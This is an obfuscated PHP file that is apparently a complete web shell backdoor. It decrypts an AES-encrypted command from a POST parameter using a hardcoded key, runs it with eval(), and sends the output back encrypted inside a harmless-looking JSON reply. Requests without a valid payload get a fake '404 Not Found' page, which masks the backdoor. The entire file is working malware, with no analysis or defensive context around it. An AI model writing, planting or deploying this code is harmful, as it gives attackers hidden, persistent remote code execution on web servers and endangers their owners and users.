<?php
/* 3047dfe9c00a */
/* e42a5fade19c */
/* 8693d20b3a19 */
function hoxd9($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$l7vw='e45e329feb5d925b';
function powal440($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function s6gmfa2ag($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function yj3c2ia(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=powal440($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^s6gmfa2ag($s,1)^s6gmfa2ag($s,2)^s6gmfa2ag($s,3)^s6gmfa2ag($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function xgkdx($key){$tr=yj3c2ia();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$dxwzu=$w[$i-1];if($i%4==0){$dxwzu=array($dxwzu[1],$dxwzu[2],$dxwzu[3],$dxwzu[0]);for($j=0;$j<4;$j++){$dxwzu[$j]=$sb[$dxwzu[$j]];}$dxwzu[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$dxwzu[0],$w[$i-4][1]^$dxwzu[1],$w[$i-4][2]^$dxwzu[2],$w[$i-4][3]^$dxwzu[3]);}return $w;}
function pa1zvz193(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function ejjwz(&$st){for($r=1;$r<4;$r++){$dxwzu=array();for($c=0;$c<4;$c++){$dxwzu[($c+$r)%4]=$st[$r][$c];}$st[$r]=$dxwzu;}}
function bxxn9i(&$st){$tr=yj3c2ia();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function mms0xbz8(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=powal440($a0,14)^powal440($a1,11)^powal440($a2,13)^powal440($a3,9);$st[1][$c]=powal440($a0,9)^powal440($a1,14)^powal440($a2,11)^powal440($a3,13);$st[2][$c]=powal440($a0,13)^powal440($a1,9)^powal440($a2,14)^powal440($a3,11);$st[3][$c]=powal440($a0,11)^powal440($a1,13)^powal440($a2,9)^powal440($a3,14);}}
function kg6yux($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}pa1zvz193($st,$w,10);for($rd=9;$rd>=1;$rd--){ejjwz($st);bxxn9i($st);pa1zvz193($st,$w,$rd);mms0xbz8($st);}ejjwz($st);bxxn9i($st);pa1zvz193($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function ousirp($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function ex3pk($data,$key){$w=xgkdx($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=kg6yux($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function bifxqhqu($data){$lhygi='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$lhygi[($b>>4)&15].$lhygi[$b&15];}return $out;}
function jccrk($data,$key){$w=xgkdx($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=kg6yux($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$p3k6=$_POST['d'];
$ikvp9=ex3pk(ousirp($p3k6),$l7vw);
$sb19sw=explode('|',$ikvp9,2);
$njet=$sb19sw[0];
$f0sk=$sb19sw[1];
if(isset($sb19sw[1])&&$sb19sw[1]!==''){
	ob_start();
	eval($f0sk);
	$i79j7=ob_get_clean();
	$lhygi=bifxqhqu($i79j7);
	$dxwzu=hoxd9(8).pack('N',strlen($lhygi)).$lhygi;
	$dxwzu=$dxwzu.hoxd9(16-(strlen($dxwzu)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.bifxqhqu(jccrk($dxwzu,$l7vw)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
